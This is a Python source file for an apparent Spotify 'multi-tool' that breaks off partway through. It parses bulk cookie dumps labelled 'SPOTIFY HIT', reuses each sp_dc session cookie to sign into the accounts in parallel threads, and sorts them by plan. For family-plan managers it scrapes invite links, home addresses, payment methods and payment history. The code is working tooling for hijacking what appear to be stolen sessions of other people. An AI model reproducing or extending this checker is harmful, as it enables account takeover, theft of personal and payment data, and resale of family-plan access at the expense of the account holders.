#!/usr/bin/env python3
"""
Spotify Multi-Tool Suite (spotify.py)
=====================================
Created for Zero.

Features:
  • /check    - Check cookies & account details
  • /link-gen - Generate family invite links
  • /remove   - Clean inactive family members
  • /exit     - Exit program

Interactive Arrow-Key Menu with ANSI styling.
"""

import os
import sys
import json
import re
import shutil
import textwrap
import requests
import threading
from concurrent.futures import ThreadPoolExecutor, as_completed
from bs4 import BeautifulSoup

# Enable VT100 ANSI escape codes on Windows consoles
if os.name == "nt":
    os.system("")

# Ensure UTF-8 output on Windows consoles
if hasattr(sys.stdout, "reconfigure"):
    sys.stdout.reconfigure(encoding="utf-8")
if hasattr(sys.stderr, "reconfigure"):
    sys.stderr.reconfigure(encoding="utf-8")


def center_console_window():
    """Centers the Windows console window on screen if running on Windows."""
    if os.name == "nt":
        try:
            import ctypes
            from ctypes import wintypes
            kernel32 = ctypes.windll.kernel32
            user32 = ctypes.windll.user32
            hwnd = kernel32.GetConsoleWindow()
            if hwnd:
                rect = wintypes.RECT()
                if user32.GetWindowRect(hwnd, ctypes.byref(rect)):
                    win_w = rect.right - rect.left
                    win_h = rect.bottom - rect.top
                    screen_w = user32.GetSystemMetrics(0)
                    screen_h = user32.GetSystemMetrics(1)
                    pos_x = max(0, (screen_w - win_w) // 2)
                    pos_y = max(0, (screen_h - win_h) // 2)
                    user32.SetWindowPos(hwnd, 0, pos_x, pos_y, 0, 0, 0x0001 | 0x0004 | 0x0040)
        except Exception:
            pass


ANSI_ESCAPE_RE = re.compile(r"\x1b\[[0-9;]*[a-zA-Z]")


def visible_length(text: str) -> int:
    """Computes the visual length of a string by stripping ANSI escape codes."""
    return len(ANSI_ESCAPE_RE.sub("", text))


def get_terminal_width() -> int:
    """Returns the current terminal width, clamped to a safe minimum of 80."""
    try:
        cols = shutil.get_terminal_size((80, 24)).columns
        return max(80, cols)
    except Exception:
        return 80


def center_line(text: str, width: int = None) -> str:
    """Pads a string with spaces to center it horizontally in the terminal."""
    if width is None:
        width = get_terminal_width()
    vis_len = visible_length(text)
    pad = max(0, (width - vis_len) // 2)
    return (" " * pad) + text


SCRIPT_DIR = os.path.dirname(os.path.abspath(__file__))
RESULTS_DIR = os.path.join(SCRIPT_DIR, "results")
os.makedirs(RESULTS_DIR, exist_ok=True)

DEFAULT_COOKIE_FILE = os.path.join(SCRIPT_DIR, "cookies.txt")
COOKIES_DIR = os.path.join(SCRIPT_DIR, "cookies")
DEFAULT_MANAGER_FILE = os.path.join(RESULTS_DIR, "manager.txt")
MANAGER_FILE = os.path.join(RESULTS_DIR, "manager.txt")
INVITED_FILE = os.path.join(RESULTS_DIR, "invited.txt")
EXPIRED_FILE = os.path.join(RESULTS_DIR, "expired.txt")
INDIVIDUAL_FILE = os.path.join(RESULTS_DIR, "individual.txt")
STUDENT_FILE = os.path.join(RESULTS_DIR, "student.txt")
LINKS_TXT_FILE = os.path.join(RESULTS_DIR, "links.txt")
LINKS_JSON_FILE = os.path.join(RESULTS_DIR, "links.json")

NUM_THREADS = 5
print_lock = threading.Lock()
file_lock = threading.Lock()

# ---------------------------------------------------------------------------
# ANSI COLOR THEME
# ---------------------------------------------------------------------------
GREEN_BRIGHT = "\033[38;2;30;215;96m"
GREEN_LIGHT  = "\033[38;2;40;240;110m"
GREEN_DARK   = "\033[38;2;20;140;60m"
RED_BRIGHT   = "\033[38;2;255;75;75m"
CYAN_BRIGHT  = "\033[38;2;0;220;255m"
YELLOW_BR    = "\033[38;2;255;210;50m"
WHITE_BOLD   = "\033[1;97m"
GRAY         = "\033[90m"
RESET        = "\033[0m"
BOLD         = "\033[1m"

BG_RED_PILL  = "\033[48;2;230;33;23m\033[1;97m"
BG_ACTIVE    = "\033[48;2;30;215;96m\033[30m\033[1m"


def clear_console():
    os.system("cls" if os.name == "nt" else "clear")


def render_banner():
    """Renders the big Spotify ASCII block logo styled with the red pill badge centered."""
    term_w = get_terminal_width()
    lines = [
        "  ██████╗ ██████╗   ██████╗  ████████╗ ██╗ ███████╗ ██╗   ██╗",
        " ██╔════╝ ██╔══██╗ ██╔═══██╗ ╚══██╔══╝ ██║ ██╔════╝ ╚██╗ ██╔╝",
        " ╚█████╗  ██████╔╝ ██║   ██║    ██║    ██║ █████╗    ╚████╔╝ ",
        "  ╚═══██╗ ██╔═══╝  ██║   ██║    ██║    ██║ ██╔══╝     ╚██╔╝  ",
        " ██████╔╝ ██║      ╚██████╔╝    ██║    ██║ ██║         ██║   ",
        " ╚═════╝  ╚═╝       ╚═════╝     ╚═╝    ╚═╝ ╚═╝         ╚═╝   "
    ]
    banner_w = 63
    margin = " " * max(0, (term_w - banner_w) // 2)
    print()
    for i, l in enumerate(lines):
        color = GREEN_LIGHT if i < 2 else (GREEN_BRIGHT if i < 4 else GREEN_DARK)
        print(f"{margin}{color}{BOLD}{l}{RESET}")
    print()
    badge_text = "  ► Zero  "
    badge_content = f"{BG_RED_PILL}{badge_text}{RESET}"
    b_margin = " " * max(0, (term_w - len(badge_text)) // 2)
    print(f"{b_margin}{badge_content}")
    print()


# ---------------------------------------------------------------------------
# TERMINAL KEYBOARD INPUT (Cross-Platform)
# ---------------------------------------------------------------------------
def read_nav_key():
    """Reads arrow keys, Enter, or digits across Windows and Linux."""
    if os.name == "nt":
        import msvcrt
        ch = msvcrt.getch()
        if ch in (b"\x00", b"\xe0"):
            ch2 = msvcrt.getch()
            if ch2 == b"H":
                return "UP"
            elif ch2 == b"P":
                return "DOWN"
            elif ch2 == b"K":
                return "UP"
            elif ch2 == b"M":
                return "DOWN"
        elif ch in (b"\r", b"\n"):
            return "ENTER"
        elif ch in (b"\x03", b"\x1b"):
            return "QUIT"
        elif ch in (b"1", b"2", b"3", b"4", b"q", b"Q", b"c", b"C", b"l", b"L", b"r", b"R"):
            return ch.decode("ascii").lower()
        return None
    else:
        import termios
        import tty
        fd = sys.stdin.fileno()
        old = termios.tcgetattr(fd)
        try:
            tty.setraw(fd)
            ch = sys.stdin.read(1)
            if ch == "\x1b":
                ch2 = sys.stdin.read(1)
                if ch2 == "[":
                    ch3 = sys.stdin.read(1)
                    if ch3 in ("A", "D"):
                        return "UP"
                    elif ch3 in ("B", "C"):
                        return "DOWN"
            elif ch in ("\r", "\n"):
                return "ENTER"
            elif ch in ("1", "2", "3", "4", "q", "Q", "c", "C", "l", "L", "r", "R"):
                return ch.lower()
            elif ch == "\x03":
                return "QUIT"
        finally:
            termios.tcsetattr(fd, termios.TCSADRAIN, old)
    return None


def wait_for_enter():
    print()
    print(center_line(f"{GRAY}[ Press Enter to return to main menu... ]{RESET}"))
    try:
        input()
    except Exception:
        pass


# ---------------------------------------------------------------------------
# SHARED COOKIE & SESSION UTILITIES
# ---------------------------------------------------------------------------
def extract_cookies_from_text(text: str) -> dict:
    cookies = {}
    trimmed = text.strip()

    if (trimmed.startswith("[") and trimmed.endswith("]")) or (trimmed.startswith("{") and trimmed.endswith("}")):
        try:
            data = json.loads(trimmed)
            if isinstance(data, list):
                for item in data:
                    if isinstance(item, dict) and "name" in item and "value" in item:
                        cookies[item["name"]] = str(item["value"])
            elif isinstance(data, dict):
                for k, v in data.items():
                    cookies[k] = str(v)
            if cookies:
                return cookies
        except Exception:
            pass

    for line in text.splitlines():
        line = line.strip()
        if not line or line.startswith("#"):
            continue
        parts = line.split("\t")
        if len(parts) >= 7:
            cookies[parts[5]] = parts[6]
            continue
        for sub in line.split(";"):
            if "=" in sub:
                k, v = sub.split("=", 1)
                cookies[k.strip()] = v.strip()

    if "sp_dc" not in cookies:
        m = re.search(r"sp_dc[\s=\t:\"]+([A-Za-z0-9_\-]+)", text)
        if m:
            cookies["sp_dc"] = m.group(1)

    return cookies


def parse_accounts_from_file(file_path: str) -> list[dict]:
    if not os.path.exists(file_path):
        raise FileNotFoundError(f"File not found: {file_path}")

    with open(file_path, "r", encoding="utf-8-sig", errors="ignore") as f:
        content = f.read()

    accounts = []

    if "SPOTIFY HIT" in content:
        raw_blocks = re.split(r"(?:✅\s*)?SPOTIFY HIT", content)
        for b in raw_blocks:
            b_str = b.strip()
            if not b_str:
                continue
            cookies = extract_cookies_from_text(b_str)
            if cookies and ("sp_dc" in cookies or len(cookies) >= 2):
                accounts.append({"cookies": cookies, "raw": b_str})
        if accounts:
            return accounts

    if content.count("# Netscape HTTP Cookie File") > 1 or content.count("# HTTP Cookie File") > 1:
        raw_blocks = re.split(r"#\s*(?:Netscape\s+)?HTTP Cookie File", content)
        for b in raw_blocks:
            b_str = b.strip()
            if not b_str:
                continue
            cookies = extract_cookies_from_text(b_str)
            if cookies and ("sp_dc" in cookies or len(cookies) >= 2):
                accounts.append({"cookies": cookies, "raw": b_str})
        if accounts:
            return accounts

    raw_blocks = re.split(r"={30,}|-{30,}", content)
    for b in raw_blocks:
        b_str = b.strip()
        if not b_str:
            continue
        cookies = extract_cookies_from_text(b_str)
        if cookies and ("sp_dc" in cookies or len(cookies) >= 2):
            accounts.append({"cookies": cookies, "raw": b_str})

    if not accounts:
        single = extract_cookies_from_text(content)
        if single and "sp_dc" in single:
            accounts.append({"cookies": single, "raw": content})

    return accounts


def create_spotify_session(cookies: dict) -> requests.Session:
    session = requests.Session()
    session.headers.update({
        "User-Agent": (
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
            "AppleWebKit/537.36 (KHTML, like Gecko) "
            "Chrome/124.0.0.0 Safari/537.36"
        ),
        "Accept-Language": "en-US,en;q=0.9",
        "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
    })
    for k, v in cookies.items():
        if not k:
            continue
        session.cookies.set(k, v, domain=".spotify.com")
        session.cookies.set(k, v, domain="spotify.com")
    return session


# ---------------------------------------------------------------------------
# BOX FORMATTERS
# ---------------------------------------------------------------------------
def print_card_box(title: str, lines: list[tuple[str, str]], status: str = "MANAGER", payment_history: list[dict] = None):
    """Renders a structured, centered terminal card box with multiline wrapping for long text like addresses,
    and an optional payment history tree at the bottom."""
    term_w = get_terminal_width()
    box_w = min(96, term_w - 2) if term_w >= 92 else max(78, term_w)
    margin = " " * max(0, (term_w - box_w) // 2)
    inner_w = box_w - 4

    if status == "MANAGER":
        border_col = GREEN_BRIGHT
        badge = f"{BG_ACTIVE} MANAGER {RESET}"
        raw_badge = " MANAGER "
    elif status == "INVITED":
        border_col = CYAN_BRIGHT
        badge = f"\033[48;2;0;180;216m\033[30m\033[1m INVITED MEMBER {RESET}"
        raw_badge = " INVITED MEMBER "
    elif status == "EXPIRED":
        border_col = RED_BRIGHT
        badge = f"\033[48;2;220;53;69m\033[1;97m EXPIRED {RESET}"
        raw_badge = " EXPIRED "
    elif status == "FULL":
        border_col = YELLOW_BR
        badge = f"\033[48;2;255;193;7m\033[30m\033[1m FULL {RESET}"
        raw_badge = " FULL "
    elif status == "INDIVIDUAL":
        border_col = "\033[38;2;147;112;219m"   # medium purple
        badge = f"\033[48;2;147;112;219m\033[1;97m INDIVIDUAL {RESET}"
        raw_badge = " INDIVIDUAL "
    elif status == "STUDENT":
        border_col = "\033[38;2;255;140;0m"      # dark orange
        badge = f"\033[48;2;255;140;0m\033[30m\033[1m STUDENT {RESET}"
        raw_badge = " STUDENT "
    else:
        border_col = YELLOW_BR
        badge = f"\033[48;2;255;193;7m\033[30m\033[1m {status} {RESET}"
        raw_badge = f" {status} "

    # Top border
    print(f"{margin}{border_col}╔{'═' * (box_w - 2)}╗{RESET}")

    # Title line
    max_title_len = inner_w - len(raw_badge)
    title_clean = title[:max_title_len]
    pad_title = max(0, inner_w - len(title_clean) - len(raw_badge))
    print(f"{margin}{border_col}║ {RESET}{WHITE_BOLD}{title_clean}{RESET}{' ' * pad_title}{badge}{border_col} ║{RESET}")

    # Divider
    print(f"{margin}{border_col}╠{'═' * (box_w - 2)}╣{RESET}")

    # Content lines with multiline text wrapping
    label_w = 12
    pref_w = 2 + label_w + 2  # 16 chars: "  " + label + ": "
    val_w = inner_w - pref_w

    for label, val in lines:
        val_str = str(val) if val is not None else ""
        chunks = textwrap.wrap(val_str, width=val_w, break_long_words=True, break_on_hyphens=False) if val_str else [""]
        for i, chunk in enumerate(chunks):
            if i == 0:
                pref = f"  {label:<{label_w}}: "
            else:
                pref = f"  {'':<{label_w}}  "
            pad = " " * max(0, val_w - len(chunk))
            row = f"{border_col}║ {RESET}{pref}{WHITE_BOLD}{chunk}{RESET}{pad}{border_col} ║{RESET}"
            print(f"{margin}{row}")

    # Optional Payment History Tree
    if payment_history is not None:
        print(f"{margin}{border_col}╠{'═' * (box_w - 2)}╣{RESET}")
        hist_title = f"  Payment History ({len(payment_history)}):"
        pad_hist = max(0, inner_w - visible_length(hist_title))
        print(f"{margin}{border_col}║ {RESET}{WHITE_BOLD}{YELLOW_BR}{hist_title}{RESET}{' ' * pad_hist}{border_col} ║{RESET}")

        if not payment_history:
            empty_msg = "  └── (No payment history records found)"
            pad_e = max(0, inner_w - visible_length(empty_msg))
            print(f"{margin}{border_col}║ {RESET}{GRAY}{empty_msg}{RESET}{' ' * pad_e}{border_col} ║{RESET}")
        else:
            for idx, h in enumerate(payment_history):
                is_last = (idx == len(payment_history) - 1)
                br = "└── " if is_last else "├── "
                d = str(h.get("date", "N/A"))
                itm = str(h.get("item", "N/A"))
                amt = str(h.get("amount", "N/A"))
                st = str(h.get("status", "Paid"))
                st_lower = st.lower()
                st_col = GREEN_BRIGHT if "paid" in st_lower else (YELLOW_BR if "await" in st_lower else RED_BRIGHT)

                full_vis = f"  {br}Date: {d} | Item: {itm} | Amount: {amt} | Status: {st}"
                full_color = (
                    f"  {CYAN_BRIGHT}{br}{RESET}{WHITE_BOLD}Date:{RESET} {d} {GRAY}|{RESET} "
                    f"{WHITE_BOLD}Item:{RESET} {itm} {GRAY}|{RESET} "
                    f"{WHITE_BOLD}Amount:{RESET} {GREEN_BRIGHT}{amt}{RESET} {GRAY}|{RESET} "
                    f"{WHITE_BOLD}Status:{RESET} {st_col}{st}{RESET}"
                )

                compact_vis = f"  {br}{d} | {itm} | {amt} | {st}"
                compact_color = (
                    f"  {CYAN_BRIGHT}{br}{RESET}{d} {GRAY}|{RESET} "
                    f"{itm} {GRAY}|{RESET} "
                    f"{GREEN_BRIGHT}{amt}{RESET} {GRAY}|{RESET} "
                    f"{st_col}{st}{RESET}"
                )

                if visible_length(full_vis) <= inner_w:
                    target_color = full_color
                    vis_len = visible_length(full_vis)
                elif visible_length(compact_vis) <= inner_w:
                    target_color = compact_color
                    vis_len = visible_length(compact_vis)
                else:
                    avail_item = max(8, inner_w - (len(br) + len(d) + len(amt) + len(st) + 14))
                    trunc_item = itm[:avail_item - 1] + "…" if len(itm) > avail_item else itm
                    t_vis = f"  {br}{d} | {trunc_item} | {amt} | {st}"
                    target_color = (
                        f"  {CYAN_BRIGHT}{br}{RESET}{d} {GRAY}|{RESET} "
                        f"{trunc_item} {GRAY}|{RESET} "
                        f"{GREEN_BRIGHT}{amt}{RESET} {GRAY}|{RESET} "
                        f"{st_col}{st}{RESET}"
                    )
                    vis_len = visible_length(t_vis)

                pad = " " * max(0, inner_w - vis_len)
                row = f"{border_col}║ {RESET}{target_color}{pad}{border_col} ║{RESET}"
                print(f"{margin}{row}")

    # Bottom border
    print(f"{margin}{border_col}╚{'═' * (box_w - 2)}╝{RESET}\n")


def print_summary_box(title: str, lines: list[str], border_color: str = GREEN_BRIGHT):
    """Renders a centered summary box."""
    term_w = get_terminal_width()
    box_w = 70
    margin = " " * max(0, (term_w - box_w) // 2)
    inner_w = box_w - 4

    top = f"{border_color}╔{'═' * (box_w - 2)}╗{RESET}"
    div = f"{border_color}╠{'═' * (box_w - 2)}╣{RESET}"
    bot = f"{border_color}╚{'═' * (box_w - 2)}╝{RESET}"

    t_vis = visible_length(title)
    l_p = max(0, (inner_w - t_vis) // 2)
    r_p = max(0, inner_w - t_vis - l_p)
    title_line = f"{border_color}║ {WHITE_BOLD}{' ' * l_p}{title}{' ' * r_p} {border_color}║{RESET}"

    print(f"{margin}{top}")
    print(f"{margin}{title_line}")
    print(f"{margin}{div}")

    for l in lines:
        v_len = visible_length(l)
        pad = max(0, inner_w - v_len)
        row = f"{border_color}║ {RESET}{l}{' ' * pad} {border_color}║{RESET}"
        print(f"{margin}{row}")

    print(f"{margin}{bot}\n")


# ---------------------------------------------------------------------------
# OPTION 1: CHECK COOKIES (check.py)
# ---------------------------------------------------------------------------
def check_single_account(account_idx: int, total_accounts: int, account_data: dict) -> dict:
    cookies = account_data["cookies"]
    raw_text = account_data["raw"]
    session = create_spotify_session(cookies)

    result = {
        "index": account_idx,
        "total": total_accounts,
        "status": "UNKNOWN",
        "source_file": account_data.get("source_file", "unknown"),
        "email": "Unknown",
        "country": "Unknown",
        "plan_name": "N/A",
        "role": "Unknown",
        "members_count": 0,
        "capacity": 6,
        "available_slots": 0,
        "raw": raw_text
    }

    em = re.search(r"Email:\s*([^\r\n]+)", raw_text)
    if em:
        result["email"] = em.group(1).strip()
    cm = re.search(r"Country:\s*([^\r\n]+)", raw_text)
    if cm:
        result["country"] = cm.group(1).strip()

    overview_url = "https://www.spotify.com/account/overview/"
    try:
        resp = session.get(overview_url, allow_redirects=True, timeout=10)
    except Exception as e:
        result["status"] = "ERROR"
        result["role"] = f"Request error: {e}"
        return result

    if "login" in resp.url or resp.status_code != 200:
        result["status"] = "EXPIRED"
        result["role"] = "Session expired"
        return result

    try:
        resp_prof = session.get("https://www.spotify.com/api/account-settings/v1/profile", timeout=6)
        if resp_prof.status_code == 200:
            pdata = resp_prof.json().get("profile", {})
            if pdata.get("email"):
                result["email"] = pdata.get("email")
            if pdata.get("country"):
                result["country"] = str(pdata.get("country")).upper()
    except Exception:
        pass

    soup = BeautifulSoup(resp.text, "html.parser")
    tag = soup.find("script", id="__NEXT_DATA__")
    plan_card = None
    shortcuts = []

    if tag and tag.string:
        try:
            pdata = json.loads(tag.string).get("props", {}).get("pageProps", {})
            widgets = pdata.get("dynamicWidgets", {})
            cards = widgets.get("PlanCard", [])
            shortcuts = widgets.get("Shortcut", [])
            if cards:
                plan_card = cards[0].get("props", {})
        except Exception:
            pass

    if not plan_card:
        result["status"] = "EXPIRED"
        result["role"] = "No subscription card found"
        return result

    result["plan_name"] = plan_card.get("planName", "Premium")
    desc = plan_card.get("description", "")
    sub_desc = plan_card.get("subDescription", "")
    facepile = plan_card.get("facePile", {})
    members = facepile.get("members", [])
    cap = facepile.get("maxCapacity", 6)

    result["members_count"] = len(members)
    result["capacity"] = cap
    result["available_slots"] = max(0, cap - len(members))

    # -----------------------------------------------------------------------
    # Plan-type detection — ORDER MATTERS:
    #   1. Student   (most specific — catch before anything else)
    #   2. Family    — ANY plan whose name contains a family keyword goes here
    #                  e.g. "Basic Family", "Premium Family", "Family Basic"
    #                  → then split into Manager vs Invited via description
    #   3. Individual / Solo / Standard / Duo / Lite / Mini / Basic (non-family)
    #   4. Catch-all — unrecognised plan → Individual (never leaks to MANAGER)
    # -----------------------------------------------------------------------
    plan_lower = result["plan_name"].lower()

    STUDENT_KEYWORDS = [
        "student", "étudiant", "estudiante", "studente", "studenten",
        "студент", "öğrenci", "학생", "sinh viên", "universitaire",
    ]

    # Family check — evaluated BEFORE individual so "Basic Family" hits here
    FAMILY_KEYWORDS = [
        "family", "famille", "familia", "famiglia",
        "familien", "aile", "gia đình", "家庭", "família",
    ]

    # Single-account plan keywords (only used when plan has NO family keyword)
    INDIVIDUAL_KEYWORDS = [
        "individual", "solo", "einzelperson", "individuel", "individuell",
        "standard", "basic", "duo", "mini", "lite", "essential",
    ]

    is_student    = any(k in plan_lower for k in STUDENT_KEYWORDS)
    is_family     = any(k in plan_lower for k in FAMILY_KEYWORDS)
    is_individual = any(k in plan_lower for k in INDIVIDUAL_KEYWORDS)

    # ── 1. Student ──────────────────────────────────────────────────────────
    if is_student:
        result["status"] = "STUDENT"
        result["role"]   = "Premium Student"
        return result

    # ── 2. Family plan → Manager vs Invited check ───────────────────────────
    if is_family:
        desc_lower    = desc.lower()
        has_member_kw = any(k in desc_lower for k in
                            ["member", "üye", "miembro", "membre", "mitglied"])

        if has_member_kw:
            is_mgr = False
        elif (
            "manager"          in desc_lower
            or "yöneticisisin" in desc_lower
            or "gestor"        in desc_lower
            or bool(sub_desc)
            or any("card"    in s.get("id", "").lower() or
                   "payment" in s.get("id", "").lower() for s in shortcuts)
            or any(k in desc_lower for k in
                   ["next bill", "bill is", "rechnung", "fatura", "cobro", "prochain"])
        ):
            is_mgr = True
        else:
            is_mgr = False

        if is_mgr:
            result["status"] = "MANAGER"
            result["role"]   = "Family Plan Manager (Admin)"
        else:
            result["status"] = "INVITED"
            result["role"]   = "Invited Family Member"

        return result

    # ── 3. Explicit individual-type plan ────────────────────────────────────
    if is_individual:
        result["status"] = "INDIVIDUAL"
        result["role"]   = result["plan_name"]   # keep real plan name e.g. "Premium Standard"
        return result

    # ── 4. Catch-all: unrecognised plan → Individual (never leak into MANAGER)
    result["status"] = "INDIVIDUAL"
    result["role"]   = result["plan_name"]
    return result


def save_account_check(res: dict):
    entry = (
        f"✅ SPOTIFY HIT\n"
        f"File: {res['source_file']}\n"
        f"Email: {res['email']}\n"
        f"Country: {res['country']}\n"
        f"Plan: {res['plan_name']}\n"
        f"Role: {res['role']}\n"
        f"{res['raw']}\n"
        f"========================================\n\n"
    )
    with file_lock:
        if res["status"] == "MANAGER":
            with open(MANAGER_FILE, "a", encoding="utf-8") as f:
                f.write(entry)
        elif res["status"] == "INVITED":
            with open(INVITED_FILE, "a", encoding="utf-8") as f:
                f.write(entry)
        elif res["status"] == "INDIVIDUAL":
            with open(INDIVIDUAL_FILE, "a", encoding="utf-8") as f:
                f.write(entry)
        elif res["status"] == "STUDENT":
            with open(STUDENT_FILE, "a", encoding="utf-8") as f:
                f.write(entry)
        else:
            with open(EXPIRED_FILE, "a", encoding="utf-8") as f:
                f.write(entry)


def run_check_cookies():
    clear_console()
    render_banner()
    print(center_line(f"{WHITE_BOLD}>>> RUNNING /check: CHECK COOKIES{RESET}") + "\n")

    # --- Collect all .txt files from the cookies/ folder ---
    cookie_files = []
    if os.path.isdir(COOKIES_DIR):
        cookie_files = sorted(
            f for f in (
                os.path.join(COOKIES_DIR, name)
                for name in os.listdir(COOKIES_DIR)
                if name.lower().endswith(".txt")
            )
            if os.path.isfile(f)
        )

    # Fallback: single cookies.txt in script root
    if not cookie_files:
        if os.path.exists(DEFAULT_COOKIE_FILE):
            cookie_files = [DEFAULT_COOKIE_FILE]
        else:
            print(center_line(f"{RED_BRIGHT}[!] No cookie files found in cookies/ folder or cookies.txt.{RESET}"))
            wait_for_enter()
            return

    print(center_line(f"{GREEN_BRIGHT}[*] Found {len(cookie_files)} cookie file(s) in cookies/ folder.{RESET}"))

    # --- Parse all accounts from all files ---
    accounts = []
    for fpath in cookie_files:
        try:
            file_accounts = parse_accounts_from_file(fpath)
            if file_accounts:
                fname = os.path.basename(fpath)
                for acc in file_accounts:
                    acc["source_file"] = fname
                accounts.extend(file_accounts)
        except Exception as e:
            print(center_line(f"{YELLOW_BR}[!] Skipping {os.path.basename(fpath)}: {e}{RESET}"))

    total = len(accounts)
    if total == 0:
        print(center_line(f"{RED_BRIGHT}[!] No valid cookie accounts found in any file.{RESET}"))
        wait_for_enter()
        return

    print(center_line(f"{GREEN_BRIGHT}[*] Loaded {total} total account(s) across {len(cookie_files)} file(s).{RESET}"))
    print(center_line(f"{GRAY}[*] Checking with {NUM_THREADS} threads...{RESET}") + "\n")

    counts = {"MANAGER": 0, "INVITED": 0, "INDIVIDUAL": 0, "STUDENT": 0, "EXPIRED": 0}

    with ThreadPoolExecutor(max_workers=NUM_THREADS) as executor:
        futures = [executor.submit(check_single_account, i, total, acc) for i, acc in enumerate(accounts, 1)]
        for fut in as_completed(futures):
            res = fut.result()
            save_account_check(res)
            st = res["status"]
            counts[st] = counts.get(st, 0) + 1

            with print_lock:
                print_card_box(
                    title=f"[{res['index']}/{total}] {res['email']}",
                    lines=[
                        ("Plan", res["plan_name"]),
                        ("Country", res["country"]),
                        ("Role", res["role"]),
                        ("Members", f"{res['members_count']} / {res['capacity']}"),
                        ("Free Slots", res["available_slots"]),
                    ],
                    status=st
                )

    print_summary_box(
        "CHECK COMPLETE SUMMARY",
        [
            f"  Total Checked : {WHITE_BOLD}{total:<12}{RESET}",
            f"  Managers      : {GREEN_BRIGHT}{counts.get('MANAGER', 0):<12}{RESET} (saved to results/manager.txt)",
            f"  Invited       : {CYAN_BRIGHT}{counts.get('INVITED', 0):<12}{RESET} (saved to results/invited.txt)",
            f"  Individual    : \033[38;2;147;112;219m{counts.get('INDIVIDUAL', 0):<12}{RESET} (saved to results/individual.txt)",
            f"  Student       : \033[38;2;255;140;0m{counts.get('STUDENT', 0):<12}{RESET} (saved to results/student.txt)",
            f"  Expired       : {RED_BRIGHT}{counts.get('EXPIRED', 0):<12}{RESET} (saved to results/expired.txt)",
        ],
        border_color=GREEN_BRIGHT,
    )
    wait_for_enter()


# ---------------------------------------------------------------------------
# OPTION 2: LINK GENERATOR (link.py)
# ---------------------------------------------------------------------------
def generate_link_for_manager(account_idx: int, total_accounts: int, account_data: dict) -> dict:
    session = create_spotify_session(account_data["cookies"])
    raw_text = account_data.get("raw", "")

    result = {
        "index": account_idx,
        "total": total_accounts,
        "status": "UNKNOWN",
        "email": "Unknown",
        "country": "Unknown",
        "plan_name": "Premium Family",
        "invite_link": None,
        "address": "Not found",
        "members_count": 0,
        "capacity": 6,
        "available_slots": 0,
        "upcoming_payment": "None",
        "payment_history": [],
    }

    em = re.search(r"Email:\s*([^\r\n]+)", raw_text)
    if em:
        result["email"] = em.group(1).strip()
    cm = re.search(r"Country:\s*([^\r\n]+)", raw_text)
    if cm:
        result["country"] = cm.group(1).strip()

    try:
        resp = session.get("https://www.spotify.com/family/home-hub/", allow_redirects=True, timeout=12)
        if "login" in resp.url or resp.status_code != 200:
            result["status"] = "EXPIRED"
            return result

        soup = BeautifulSoup(resp.text, "html.parser")
        tag = soup.find("script", id="__NEXT_DATA__")
        if tag and tag.string:
            pdata = json.loads(tag.string).get("props", {}).get("pageProps", {})
            hub = pdata.get("homeHubData", {})
            if hub:
                token = hub.get("inviteToken")
                if token:
                    result["invite_link"] = f"https://www.spotify.com/family/join/invite/{token}/"
                addr = hub.get("address")
                if addr:
                    result["address"] = str(addr).strip()
                cap = int(hub.get("maxCapacity", 6))
                result["capacity"] = cap
                members = hub.get("members", [])
                result["members_count"] = len(members)
                result["available_slots"] = max(0, cap - len(members))
                result["status"] = "SUCCESS"
    except Exception:
        pass

    if result["status"] == "SUCCESS":
        # Fetch Upcoming Payment and Payment History
        try:
            r_pay = session.get("https://www.spotify.com/account/payment-history/", allow_redirects=True, timeout=12)
            if "login" not in r_pay.url and r_pay.status_code == 200:
                soup_pay = BeautifulSoup(r_pay.text, "html.parser")
                tag_pay = soup_pay.find("script", id="__NEXT_DATA__")
                if tag_pay and tag_pay.string:
                    pay_props = json.loads(tag_pay.string).get("props", {}).get("pageProps", {})

                    # 1. Upcoming Payment
                    pinfo = pay_props.get("paymentInfoSectionResult", {})
                    if pinfo and pinfo.get("card"):
                        sections = pinfo.get("card", {}).get("sections", [])
                        for s_item in sections:
                            msg = s_item.get("message", "").strip()
                            pm = s_item.get("paymentMethod", {})
                            pm_lbl = pm.get("label", "").strip()
                            pm_brand = pm.get("iconAltText", "").strip()
                            method_str = f"{pm_brand} {pm_lbl}".strip()
                            if msg:
                                result["upcoming_payment"] = f"{msg} ({method_str})" if method_str else msg
                                break

                    # 2. Payment History Invoices
                    phist = pay_props.get("paymentHistoryResult", {})
                    invoices = phist.get("invoices", []) if phist else []
                    for inv in invoices:
                        d_sold = inv.get("formattedSoldAt") or "N/A"
                        amt = inv.get("formattedAmountSummary") or "N/A"
                        line_items = inv.get("lineItems", [])
                        item_names = []
                        item_status = "Paid"
                        if line_items:
                            for li in line_items:
                                name = li.get("product", {}).get("name") or li.get("product", {}).get("type")
                                if name:
                                    item_names.append(name)
                            st_obj = line_items[0].get("status", {})
                            item_status = st_obj.get("label") or "Paid"
                        item_name = ", ".join(item_names) if item_names else "Spotify Premium"
                        result["payment_history"].append({
                            "date": d_sold,
                            "item": item_name,
                            "amount": amt,
                            "status": item_status,
                        })
        except Exception:
            pass

        # Fallback upcoming payment if single-payment / awaiting payment / expired card
        if result["upcoming_payment"] == "None":
            for h in result["payment_history"]:
                if "await" in h.get("status", "").lower():
                    result["upcoming_payment"] = f"Awaiting payment: {h.get('amount')} ({h.get('date')})"
                    break

        if result["upcoming_payment"] == "None":
            exp_date = None
            exp_match = re.search(r"EXPIRE\s*:\s*([^\r\n]+)", raw_text, re.IGNORECASE)
            if exp_match and exp_match.group(1).strip().upper() != "N/A":
                exp_date = exp_match.group(1).strip()
            else:
                fm = re.search(r"File:\s*([^\r\n]+)", raw_text)
                if fm:
                    orig = os.path.join(COOKIES_DIR, fm.group(1).strip())
                    if os.path.exists(orig):
                        try:
                            with open(orig, "r", encoding="utf-8", errors="ignore") as f_orig:
                                em = re.search(r"EXPIRE\s*:\s*([^\r\n]+)", f_orig.read(), re.IGNORECASE)
                                if em and em.group(1).strip().upper() != "N/A":
                                    exp_date = em.group(1).strip()
                        except Exception:
                            pass
            if exp_date:
                result["upcoming_payment"] = f"Single Payment (Expires {exp_date})"

        return result

    result["status"] = "FAILED"
    return result


def run_link_generator():
    clear_console()
    render_banner()
    print(center_line(f"{WHITE_BOLD}>>> RUNNING /link-gen: FAMILY LINK GENERATOR{RESET}") + "\n")

    input_file = DEFAULT_MANAGER_FILE
    if not os.path.exists(input_file):
        alt = os.path.join(SCRIPT_DIR, "manager.txt")
        if os.path.exists(alt):
            input_file = alt
        else:
